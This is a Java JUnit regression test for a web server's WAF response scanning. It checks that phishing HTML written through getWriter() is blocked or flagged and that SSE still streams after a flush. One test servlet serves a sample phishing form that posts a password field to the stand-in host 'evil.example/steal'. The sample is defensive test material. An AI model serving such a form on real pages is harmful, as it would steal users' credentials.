package com.openweb.owc.tests;

import static org.assertj.core.api.Assertions.assertThat;

import java.io.IOException;
import java.io.PrintWriter;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;

import jakarta.servlet.http.HttpServlet;
import jakarta.servlet.http.HttpServletRequest;
import jakarta.servlet.http.HttpServletResponse;

import org.junit.jupiter.api.AfterEach;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.io.TempDir;

import com.openweb.owc.bootstrap.OwcServer;
import com.openweb.owc.bootstrap.OwcServerBuilder;
import com.openweb.owc.core.lifecycle.LifecycleState;

/**
 * R8-CROSS-02 回归：getWriter() 路径的 WAF 有界缓冲/block/detect/SSE 与 OutputStream 路径一致。
 */
class R8CrossWafWriterBehaviorTest {

    @TempDir
    Path tempDir;

    private OwcServer server;

    private static final String PHISH = "<html><body><form method=\"post\" action=\"https://evil.example/steal\">"
            + "<input name=\"pwd\"></form></body></html>";

    public static class WriterPhishServlet extends HttpServlet {
        private static final long serialVersionUID = 1L;

        @Override
        protected void doGet(HttpServletRequest req, HttpServletResponse resp) throws IOException {
            resp.setContentType("text/html;charset=UTF-8");
            PrintWriter w = resp.getWriter();
            w.write("a".repeat(9000)); // 越过 8192 缓冲界，但 < WAF cap 1MiB
            w.write(PHISH);            // 无显式 flush；返回时整体扫描
        }
    }

    public static class WriterSseServlet extends HttpServlet {
        private static final long serialVersionUID = 1L;

        @Override
        protected void doGet(HttpServletRequest req, HttpServletResponse resp) throws IOException {
            resp.setContentType("text/event-stream;charset=UTF-8");
            PrintWriter w = resp.getWriter();
            w.write("chunk1\n");
            w.flush(); // 显式 flush：边界扫描前缀 → 未拦截 → 切回流式
            try {
                Thread.sleep(500);
            } catch (InterruptedException e) {
                Thread.currentThread().interrupt();
            }
            w.write("chunk2\n");
        }
    }

    @AfterEach
    void tearDown() throws Exception {
        if (server != null) {
            if (server.getState() == LifecycleState.STARTED) {
                server.stop();
            }
            if (server.getState() != LifecycleState.DESTROYED) {
                server.destroy();
            }
            server = null;
        }
    }

    private void start(String mode) throws Exception {
        Path conf = tempDir.resolve("conf");
        Files.createDirectories(conf);
        Path cfg = conf.resolve("server.json");
        Files.writeString(cfg, "{ \"waf\": { \"enabled\": true, \"mode\": \"" + mode
                + "\", \"anomalyThreshold\": 4, \"response\": { \"enabled\": true, \"crs\": true,"
                + " \"phishing\": true } } }", StandardCharsets.UTF_8);
        server = OwcServerBuilder.create().baseDir(tempDir).configFile(cfg).port(0)
                .webapp(ctx -> {
                    ctx.addServlet("writerphish", WriterPhishServlet.class).addMapping("/writerphish");
                    ctx.addServlet("writersse", WriterSseServlet.class).addMapping("/writersse");
                }).start();
    }

    @Test
    void writerPhishIsBlockedAndWriterSseStreams() throws Exception {
        start("block");
        try (H2TestClient client = new H2TestClient(server.port())) {
            client.connectPriorKnowledge();
            client.sendGet(1, "/writerphish");
            H2TestClient.Response ph = client.awaitEnd(1, 8_000);
            assertThat(ph.status).isEqualTo(403);
            assertThat(ph.header("x-owc-waf")).isEqualTo("blocked");
            assertThat(ph.bodyText()).contains("blocked by OWC WAF").doesNotContain("evil.example");
            assertThat(ph.endStream).isTrue();

            long t0 = System.currentTimeMillis();
            client.sendGet(3, "/writersse");
            H2TestClient.Response early = client.awaitBody(3, 7, 900); // "chunk1\n"
            long tEarly = System.currentTimeMillis() - t0;
            H2TestClient.Response full = client.awaitEnd(3, 8_000);
            System.out.println("[R8-WBEHAV] writer SSE early=" + (early != null) + " elapsedMs=" + tEarly
                    + " full=" + (full == null ? null : full.bodyText().replace("\n", "|")));
            assertThat(early).as("Writer explicit flush must trigger boundary scan then stream").isNotNull();
            assertThat(tEarly).isLessThan(900L);
            assertThat(full).isNotNull();
            assertThat(full.status).isEqualTo(200);
            assertThat(full.bodyText()).contains("chunk1").contains("chunk2");
        }
    }

    @Test
    void writerPhishDetectIsMarkedWithHeaders() throws Exception {
        start("detect");
        try (H2TestClient client = new H2TestClient(server.port())) {
            client.connectPriorKnowledge();
            client.sendGet(1, "/writerphish");
            H2TestClient.Response r = client.awaitEnd(1, 8_000);
            System.out.println("[R8-WBEHAV] writer detect: status=" + r.status + " len=" + r.body.size()
                    + " hdr=" + r.header("x-owc-waf") + " reqId=" + (r.header("x-owc-request-id") != null));
            assertThat(r.status).isEqualTo(200);
            assertThat(r.header("x-owc-waf")).isEqualTo("detected");
            assertThat(r.header("x-owc-request-id")).isNotBlank();
            assertThat(r.bodyText()).contains("evil.example");
        }
    }
}
